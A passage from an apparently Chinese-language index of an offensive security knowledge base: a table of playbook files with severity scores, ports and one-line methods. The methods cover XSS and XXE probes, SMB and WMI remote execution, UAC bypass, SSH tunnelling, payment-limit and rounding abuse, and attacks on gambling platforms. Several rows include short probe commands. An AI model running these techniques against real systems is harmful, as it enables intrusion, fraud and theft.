| `windows-sharepoint-and-teams.md` | high | 8.1 | 443,80 | 通用（SPO 订阅版 / Server 20 | 三条边界分别判定——链接是否匿名可读可写、ACL 是否继承过宽、令牌能换到什么；任一条成立即等于绕开登录读走文件 |
| `windows-smb-share-runnable.md` | high | 7.5 | 445,139 | 通用（SMB 2.1／3.1.1，Serve | `nxc smb <TARGET> -u <USER> -p '<PASS>' --shares` 先看读写下标，再 `smbmap -r` |
| `windows-token-manipulation.md` | high | 8.6 | — | 通用（Vista 起 UAC，Win8 起  | 令牌是访问检查的唯一凭据——「以谁的身份运行」最终只落到开句柄、复制令牌、改会话或完整性、创建进程这四件事 |
| `windows-uac-and-privilege-abuse.md` | high | 8.4 | 135,445,139,49152-65535 | 通用 | 从中完整性拿到高完整性只有四条路（自动提权程序劫持／COM 提权接口／令牌或管道模拟／服务配置可写），判据是 `whoami /groups |
| `windows-wmi-runnable.md` | high | 8.1 | 135,445,5985,49152-65535 | 通用（Windows 10／11／Serve | `wmic /node:<TARGET> /user:<DOMAIN>\<USER> /password:'<PASS>' process  |
| `withdrawal-limit-bypass.md` | high | 8.2 | 80,443 | 通用 | 限额若只在建单时查一次、又不与冻结同事务，10 个并发就能提走 10 倍 |
| `xboard-open-registration-foothold.md` | high | 8.0 | 80,443 | 2024–2026 在野 | /api/v1/guest/comm/config 回 {"data":{"tos_url"...}} 即命中 |
| `xboard-v2board-panel-cve-2026.md` | high | 8.2 | 80,443 | v2board 1.6.1、django-s | 面板接口把"用户可控 key"直接当授权凭据（CWE-639）；订阅 token 可枚举；工单附件 IDOR |
| `xpath-and-ldap-blind.md` | high | 8.2 | 80,443,389,636 | 通用 | 先让过滤器恒真定生死，再用通配符／substring 逐字符还原账号、口令散列与 AD 敏感属性 |
| `xs-leaks-browser-sidechannel.md` | high | 7.6 | 80,443 | 通用 | 找一个"跨站可触发 + 结果有差异"的接口，把差异转成攻击页能读到的信号（事件/时间/帧数/缓存） |
| `xss-filter-bypass-modern.md` | high | 7.5 | 80,443 | 通用 | 先用探针定上下文（HTML／属性／JS 串／URL／CSS／模板），再用浏览器能解析而正则看不见的写法变形 |
| `xss-in-document-and-preview.md` | high | 8.6 | 80,443 | 通用 | 预览面把"文件内容"渲染成"页面"，脚本来源从参数变成文件本身——一个 PDF 的字体矩阵或 docx 的超链接就能在主域执行 |
| `xss-runnable.md` | high | 7.4 | 80,443 | 通用 | 先 `curl -s "<T>/search?q=<img src=x onerror=alert(1)>"` 看是否原样回显，再判 CSP |
| `xxe-and-xinclude.md` | high | 8.6 | 80,443 | 通用 | 先一条内部实体探针判 DTD 是否被展开，再按「带内回显／参数实体带外／报错外带」三档换通道 |
| `xxe-oob-runnable.md` | high | 8.2 | 80,443 | 通用 | `curl -X POST "<T>/api/xml" -H 'Content-Type: application/xml' --data- |
| `xxe-runnable.md` | high | 8.6 | 80,443 | 通用 | 先发 `<!ENTITY x "t">` 探实体是否展开，展开就走带内，不展开改参数实体外带 |
| `yenhu-three-stage-delivery.md` | high | 8.0 | 80,443,1688,1888 | 2025Q4–2026Q4 在野样本 | 三阶段：签名下载器 → 无导入表 shellcode → 反射加载 DLL 注入 tracerpt.exe；载荷全程不落盘 |
| `zookeeper-abuse.md` | high | 8.6 | 2181,2182,2183,2888,3888,8080 | 通用 | 先发 srvr／mntr／envi 判版本与配置，再裸连 2181 用 ls／get 读 znode，getAcl 判是否 world:an |
| `account-enumeration-and-oracle.md` | medium | 5.8 | 80,443 | 通用 | "查无此号"有无数种说法——文案、状态码、长度、耗时、锁定行为，每一种都是一台预言机 |
| `adb-recon-runnable.md` | medium | 5.3 | 5037／5555 | 通用（Android 7–16） | 给定包名起手即跑 adb shell dumpsys package <PKG> \| egrep 'versionName\|versio |
| `adversary-infrastructure-attribution.md` | medium | 6.5 | 80,443,8443,53 | 2026-11 | 从域名／证书、托管／ASN、实现指纹三轴取锚点；按"同密钥级证据"到"仅同托管商"四档标结论强度 |
| `ai-data-provenance-and-licensing.md` | medium | 5.8 | 443,8080,9000 | 2026-11 | 语料里每一条都该能回答三个问题——从哪来、按什么许可、凭什么用它训练 |
| `android-root-detection-bypass.md` | medium | 6.8 | — | 通用（Android 8–16，Magisk | root 检测九成是「文件路径 + 包名 + props + su 可执行」四张查表，隐藏方案覆盖这四项后只剩 Play Integrity |
| `asset-inventory-and-ownership.md` | medium | 5.5 | — | 2026-11 | 台账的成功判据是"任取一条资产，30 秒内答出谁负责、跑什么、暴露在哪"；字段只留驱动动作的 8 个，归属靠认领加到期默认接管，变更走替换而 |
| `baowang-multitenant-discovery.md` | medium | 5.0 | 80,443 | 任意 | 静态桶域名里带着 siteCode，换成数字就是换租户 |
| `baowang-risk-rule-extraction.md` | medium | 6.8 | 80,443 | 通用 | 风控没有文档，只有差分——同一动作只改一个维度，响应的差异就是规则本身 |
| `browser-automation-and-headless-abuse.md` | medium | 6.8 | 80,443 | 通用 | 检测分三层——协议层（TLS 与 CDP）、环境层（无头痕迹）、行为层（时序与轨迹）；三层同时过关才像人 |
| `browser-sandbox-and-isolation.md` | medium | 6.5 | 80,443 | 通用 | 隔离等级决定"一个页面能否够到另一个源的地址空间"——判据是可观测的响应头、进程归属与能力开关，而非浏览器版本号 |
| `bug-bounty-and-vdp-operations.md` | medium | 0.0 | 443,80,8080,8443 | 2026-11 | 范围写清"哪些资产、哪些手法、哪些后果"，奖励按影响而非按漏洞类型定，去重与仲裁靠时间戳 + 可复现环境，闭环只认"已修复 + 已复测" |
| `captcha-solver-integration.md` | medium | 6.5 | 80,443 | 通用 | 验证码不是"难不难"的问题，是"token 是否一次性、是否绑会话"的问题 |
| `certificate-transparency-recon.md` | medium | 5.3 | 443,8443,465 | 通用 | 用 crt.sh 的 identity／name 两条通道拉全量证书，再按 SAN 与 issuer 把活子域、历史子域、私有 CA、泛证书 |
| `clickjacking-ui-redress.md` | medium | 5.8 | 80,443 | 通用 | 先看响应头是否缺 XFO 与 frame-ancestors，再用透明 iframe 对齐敏感按钮，验证点击后状态真的变更 |
| `client-side-storage-and-cache-audit.md` | medium | 6.4 | 80,443 | 通用 | 审计不是"看有没有 localStorage"，而是把每个落点按"存了什么／活多久／谁能读／登出清不清"四列拉平 |
| `cloud-asset-runnable.md` | medium | 5.3 | 80,443 | 通用（asnmap 1.1+、cloud_e | `whois -h whois.cymru.com " -v <IP>"` 拿 ASN 与 BGP 前缀，`asnmap -a AS<ASN |
| `cloud-quota-and-rate-abuse.md` | medium | 6.8 | 443 | 通用 | 比对当前配额与默认值、查提额审批与 CloudTrail 记录、再看限流是账号级还是 key 级；判据是一把低权 key 能否把整账号打到  |
| `content-rights-and-copyright-abuse.md` | medium | 6.6 | 80,443 | 通用 | 版权缺口不在"有没有投诉入口"，而在资源 URL 能否被第三方无限取用、下架是否真删干净 |
| `css-injection-and-exfil.md` | medium | 6.1 | 80,443 | 通用 | 找到用户可控的 style 或 <style> 插值，用属性选择器把页面里的敏感值一位一位变成出站请求 |
| `currency-conversion-snapshot-abuse.md` | medium | 6.8 | 80,443 | 通用 | 一笔订单里有三个汇率——下单、成单、结算；只要其中一个能被挑，换算就是提款口 |
| `currency-rounding-attack.md` | medium | 6.8 | 80,443 | 通用 | 一分的偏差单笔无害，一万笔就是一笔可提现的余额，前提是舍入方向由客户端或固定单向 |
| `darkweb-marketplace-ops.md` | medium | 5.3 | — | 2026-11 | 观察市场的产出是"这类货从哪来、能否真交付、谁在控盘"，不是"这里有个黑市"；一切交易机制只做字段级记录 |
| `dir-brute-runnable.md` | medium | 5.3 | 80,443,8080,8443,8888 | 通用（SecLists 2024 版字典路径 | `feroxbuster -u https://<TARGET> -w raft-medium-directories.txt -x php |
| `dnssec-gaps.md` | medium | 5.9 | 53,853 | 通用 | 先判父区 DS 是否存在，再判子区是否真签；两者不一致处（断链、岛式签名、opt-out 区间）就是可被伪造的解析面 |
| `download-bandwidth-and-range-abuse.md` | medium | 6.9 | 80,443 | 通用 | 限额若按请求次数计而下载按字节发生，一个 Range 头就能把一次配额拆成任意多次 |
| `ffuf-dir-and-param-fuzz-playbook.md` | medium | 5.3 | 80,443,8080,8443,8888 | 通用（ffuf v2.1.0 及以上；Sec | `ffuf -u https://<TARGET>/FUZZ -w raft-medium-directories.txt -mc 200, |
| `fingerprint-runnable.md` | medium | 4.3 | 80,443,8080,8443 | 通用（favicon 哈希按 Shodan  | `whatweb -a 3 -i alive.txt` 拿框架与版本，`httpx -td -favicon` 批量打标，再用 `pytho |
| `invoice-number-collision.md` | medium | 6.8 | 80,443 | 通用 | 单据号是账务的唯一锚点，一旦重复，两张票就都成了真的 |
| `ios-jailbreak-detection-bypass.md` | medium | 6.6 | — | 通用（iOS 14–18，palera1n／ | 越狱检测是"路径黑名单 ＋ 能 fork ＋ 镜像里有 Substrate"三件套，隐藏插件把三者同时抹平后只剩代码签名自检 |
| `ios-static-triage-runnable.md` | medium | 6.5 | — | 通用 | 五条命令吃透一个 IPA；命令：codesign -d --entitlements :- <TARGET>.app 2>/dev/null |
| `m3u8-aes-key-leak-download.md` | medium | 6.8 | 80,443 | 通用 | 播放页拿 m3u8 → 读 #EXT-X-KEY 的 URI → 若 key 接口不校验 Referer/签名，则整站片源可批量下 |
| `malware-analysis-workflow.md` | medium | 0.0 | — | 通用 | 先固定样本标识与处置链，再用静态定"能做什么"、动态定"实际做了什么"，最后用 IOC＋规则把结论变成可复用的检测能力 |
| `model-evaluation-and-redteam.md` | medium | 5.3 | — | 2026-11 | 评测的价值不在「通过」两个字，而在可复现的 ASR 数字与只降不升的回归线 |
| `nickname-spoofing-and-homograph.md` | medium | 6.5 | 80,443 | 通用 | 存储的是码点，人眼看到的是渲染——两者之间的差就是仿冒空间 |
| `nmap-service-probe-playbook.md` | medium | 5.3 | 1-65535,80,443,8080,8443,7001,6379,3306,8888 | 通用（Nmap 7.90 及以上；NSE 按 | 先 `nmap -Pn -sS -p- --min-rate 3000 --open -oA` 出开放面，再对开放端口 `-sV --ver |
| `open-redirect-matrix.md` | medium | 6.1 | 80,443 | 通用 | 找所有「带 url/next/redirect/return 且响应 302 或写 location.href」的点，先定校验逻辑再挑编码绕 |
| `open-redirect-runnable.md` | medium | 6.1 | 80,443 | 通用 | `curl -sI "<T>/login?next=https://evil.example" -o /dev/null -w '%{red |
| `packer-and-loader-detection.md` | medium | 0.0 | — | 通用 | 先用熵与节表判"是不是壳"，再用导入表与 OEP 判"壳有多硬"，最后用内存扫描判"是不是内存加载"；判据是磁盘与内存两份镜像不一致 |
| `pe-anti-debug-bypass.md` | medium | 6.5 | — | 通用（Windows 7–11） | 逐项确认样本在用哪种反调试，再按"改返回值 / 改 PEB / 去钩子"对位绕过，判据是断点后能连续单步跑完校验函数 |
| `port-scan-runnable.md` | medium | 5.3 | 1-65535,22,80,443,3306,6379,7001,8080,8888 | 通用（masscan 需 root 与 li | `masscan -p1-65535 --rate 2000 -iL targets.txt -oG` 先出全端口开放面，再用 `nmap  |
| `post-engagement-cleanup.md` | medium | 0.0 | 22,443,3306,6379 | 2026-11 | 收尾按"撤持久化→撤账号密钥→撤通道→销毁数据"的顺序走，逐条"定位-删除-复验不存在"，产出交付清单与复测排期 |
| `price-per-unit-confusion.md` | medium | 6.9 | 80,443 | 通用 | 先看 pack_size 有没有进乘法，再把 unit 从 kg 换成 piece，最后换 specId 用大杯价出小杯 |
| `proxy-subscription-resale-abuse.md` | medium | 6.9 | 80,443 | 2026 在野 | 订阅 token 一旦可共享，一份套餐就被拆成 30 个车位卖，限速与流量统计全在客户端上报 |
| `purple-team-exercise-design.md` | medium | 0.0 | 443,22,3389,8080 | 2026-11 | 一次演练只出一条攻击链；红队按链执行、蓝队只看遥测，度量用 MTTD／MTTR／覆盖率三数，产出必须是能回归的检测规则与用例 |
| `quic-and-h3.md` | medium | 7.4 | 443/udp,80/udp | 通用 | 用 h3 的 0-RTT 早数据重放与连接迁移打应用层幂等与五元组型访问控制，再用 UDP 443 的检测盲区做隐蔽通道 |
| `red-team-scoping.md` | medium | 0.0 | — | 2026-11 | 范围的判据是可机械判定——给一个 IP 或域名，双方能在 30 秒内一致回答"在不在范围内"，否则范围还没定完 |
| `residential-proxy-hijack-rotation.md` | medium | 6.0 | — | 2026-09–10 监测数据 | 国内 89% 风险 IP 是"劫持共用代理"（真实家庭出口被植入代理），硬封会连坐真实用户；风险 IP 半衰期约 5 天 |
| `security-metrics-dashboard.md` | medium | 0.0 | — | 2026-11 | 每个图先写清"数据源表、分子分母、去重键、截止时刻"，四行写不全的不上图；一个指标必须配一个对冲指标，否则它一定会被单侧优化 |
| `session-revocation-and-logout-abuse.md` | medium | 6.9 | 80,443 | 通用 | 登出只清了当前 cookie，Redis 会话、JWT、SP 本地态、移动端 refresh、CDN 缓存里还留着五份可用的"我" |
| `short-video-traffic-hijacking.md` | medium | 6.8 | 80,443 | 2026 在野 | 引流把"链接"拆成文本、图像、音频三种载体，判据必须在归一化之后再看命中 |
| `sms-bomb-and-enum.md` | medium | 5.3 | 80, 443 | 任意 | - /api/sms/send、/api/user/register、/api/user/findpwd、/api/login（图形/短信验 |
| `ssh-and-tunnel-runnable.md` | medium | 6.5 | 22, 2222, 8080, 1080, 3389 | 通用；`-J` 需 OpenSSH 7.3+ | ssh -D 1080 -N -f user@<TARGET> 起 socks5，再 proxychains4 -q nxc smb <IN |
| `subdomain-enum-runnable.md` | medium | 5.3 | 53,80,443 | 通用（subfinder v2.6+／ama | `subfinder -d <DOMAIN> -all -recursive` + `amass enum -passive` + `crt |
| `tax-and-fee-manipulation.md` | medium | 6.8 | 80,443 | 通用 | 把请求里的 tax_rate 改 0 看税是否跟着变，再伪造免税资格，最后用 1 分订单抹掉固定服务费 |
| `temp-email-bulk-register-2026.md` | medium | 6.5 | 80,443 | 2026 在野 | 数据表明 2026 上半年新增临时邮箱域名 15.92 万（占新增邮箱域 66%）；接码号是"库存状态"而非号码类型 |
| `threat-hunting-hypothesis-library.md` | medium | 0.0 | — | 2026-11 | 假设必须是"实体＋行为＋时间窗＋应出现的遥测＋推翻条件"五件套；缺推翻条件的不是假设，是担心 |
| `threat-intelligence-operations.md` | medium | 0.0 | 443,53,8080,8443 | 2026-11 | 情报价值＝置信度 × 时效 × 可落地性；每条 IOC 必须带 TTL 与消费点（检测规则／阻断名单），落地不了的情报不进库 |
| `ti-feed-ingestion.md` | medium | 0.0 | 443,53,8080 | 2026-11 | 接入的判据不是接了多少源，而是每条指标都能回答：谁给的、规范成什么、何时退役、落在哪条规则上 |
| `vulnerability-disclosure-program.md` | medium | 5.0 | 443 | 2026-11 | 披露计划是一份对外契约，四个要素写死才有执行力：唯一入口（security.txt + 邮箱 + PGP）、四段时钟（受理 2 日／定级 5 |
| `web-push-abuse.md` | medium | 6.5 | 80,443 | 通用 | 订阅端点是能力 URL，谁拿到它加上发送权就能向该用户投递任意标题与跳转；判据是登出后仍能收到、且通知里的链接由服务端可写 |
| `web-worker-and-sharedarray-abuse.md` | medium | 6.9 | 80,443 | 通用 | SAB 只在跨源隔离下存在，而它一旦存在就白送一个亚毫秒计时器——Worker 面的问题一半在"隔离没开"，一半在"消息没校验" |
| `window-opener-and-tabnabbing.md` | medium | 6.1 | 80,443 | 通用 | 新窗口拿到 opener 就能改写原标签的 location，把用户自己的标签换成钓鱼页——判据是新窗口里 `window.opener`  |
| `windows-enum-runnable.md` | medium | 6.5 | 445,5985,3389,135 | 通用（Windows 10／11／Serve | 落地后第一条命令 `whoami /all` 判令牌与组，再 `systeminfo` + `wmic qfe` 判补丁面 |
| `windows-eventlog-runnable.md` | medium | 5.5 | 445,5985,3389 | 通用（Windows 10／11／Serve | `wevtutil qe Security /c:20 /rd:true /f:text` 先看最近安全事件，再 `wevtutil epl |
| `24h-loop-playbook.md` | info | 0.0 | — | 2026-11 | 每轮只做"读状态 → 跑一轮允许动作 → 选 1-2 条路径深入 → 写回状态与证据"，一轮不超 60-90 分钟 |
| `baowang-apk-triage.md` | info | 0 | 80,443 | 任意 | 先看 assets/ 里有没有 H5 业务包，没有就直接放弃这条线 |
| `c2-framework-landscape-2026.md` | info | 0.0 | 443,80,53 | 2026 Q2 快照 | 2026 的 C2 选择按"操作者层级"分；检测难点从用户态 hook 转到调用栈(unwind metadata)与云 API 行为 |
| `dead-end-registry-2026-11.md` | info | 0 | 80,443 | 任意 | 开工前先看这张表，命中就跳过 |
| `doctrine-lifeline-first.md` | info | 0 | 80,443 | 任意 | 先定位命脉（资金/数据/权限），再谈价 |
| `egress-blocked-countermeasures.md` | info | 0 | 80,443 | 任意 | 先分清是「TLS 指纹」「IP/地域」「路径」哪一层在挡，再选绕法 |
| `exploit-trade-and-market-2026.md` | info | 0.0 | — | 2026-01-01 ~ 2026-10-2 | 广告里"0-day"多数是销售话术；221 条分类里只有 2 条点了 CVE —— 判读靠"有没有版本/CVE/可核验细节" |
| `hardening-checklist-blue.md` | info | 0.0 | — | 2026-11 | 每条红队手法都有一条对应的"控制点 + 验证方法"；按 P0/P1/P2 排，客户才付费 |
| `reconnaissance-asset-graph.md` | info | 0.0 | 80,443,8080,8443 | 2026-11 | 从种子域名出发，用证书／ASN／云资源扩面，只拿强锚点（favicon／桶名／客服ID／钱包）建边，产出可去重、可监控的资产图谱 |
| `report-and-pricing-playbook.md` | info | 0.0 | — | 2026-11 | 先按"能造成多少可核对的收入损失"给条目排队，再倒推 severity／CVSS 与报价档；报价数字比实际可造成损失低一级，用证据往上加 |
| `report-review-and-quality-bar.md` | info | 0.0 | — | 2026-11 | 每条发现必须过"自审→盲复现→交付审"三道闸，任一道缺判据或证据编号即退回；质量线是"换人能照着报告复现" |
| `security-champion-and-training.md` | info | 0.0 | — | 2026-11 | 联络人是业务侧的安全接口而非兼职客服，选人看影响力大于技术力；培训按"角色 × 时刻"拆成 15 分钟微课，考核只考场景判断与参与度，钓鱼演 |
| `sources-2026-11-sweep.md` | info | 0.0 | — | 2026-11-17 | 两轮共新增 34 条条目（第一轮面 22 条 + 第二轮项目与打法 12 条），全部来自下列公开来源；每条条目末尾「参考」段可定位到具体出处 |
| `target-prequalification.md` | info | 0 | 80,443 | 任意 | 先跑四组探针，任一不达标就换目标 |
| `target-profiling-methodology.md` | info | 0.0 | — | 2026-11 | 用 90 分钟把目标压成五张画布（业务模式／资金流／组织外包／技术栈／命脉），产出一张能复用给同族的画像卡；判据是能一句话说出"它最怕哪条流 |
| `team-handoff-and-knowledge-ops.md` | info | 0.0 | — | 2026-11 | 交接以"接手人 30 分钟能复跑一条已验证链路、2 小时不用问原作者"为合格线；知识以一条一卡、六节固定、可检索标题沉淀 |
| `threat-modeling-for-targets.md` | info | 0.0 | 80,443 | 2026-11 | 先画三条线——钱怎么走、数据怎么流、谁能对谁做什么——再决定测什么、按什么顺序测 |
| `tls-fingerprint-impersonate-2026.md` | info | 0.0 | 80,443 | 2024–2026 | 请求在"内容层"完全正常但被 403/412 —— 说明卡在 TLS/HTTP2 指纹或浏览器环境，而不是参数 |
| `toolchain-matrix-2026.md` | info | 0.0 | — | 2026-11 | 每个阶段固定 2-3 个工具 + 1 条判据；工具换，判据不变 |
| `vendor2-php-knockout-fingerprint.md` | info | 0 | 80,443 | 2024–2026 在野 | 静态资源走 fs2.400cdn.com/p/shark/<brand>/，页面是 Knockout data-bind |

## 五、按面分组（文件名前缀）

`windows` 26、`api` 19、`payment` 19、`baowang` 17、`ad` 14、`cloud` 11、`linux` 10、`container` 9、`airport` 7、`apk` 7、`game` 6、`k8s` 6、`kyc` 6、`ai` 5、`android` 5、`aws` 5、`cdn` 5、`file` 5、`gambling` 5、`github` 5、`ios` 5、`mobile` 5、`ssrf` 5、`affiliate` 4、`browser` 4、`client` 4、`cs` 4、`data` 4、`faka` 4、`http` 4、`im` 4、`macos` 4、`multi` 4、`oauth` 4、`redis` 4、`serverless` 4、`sms` 4、`subscription` 4、`tls` 4、`web` 4
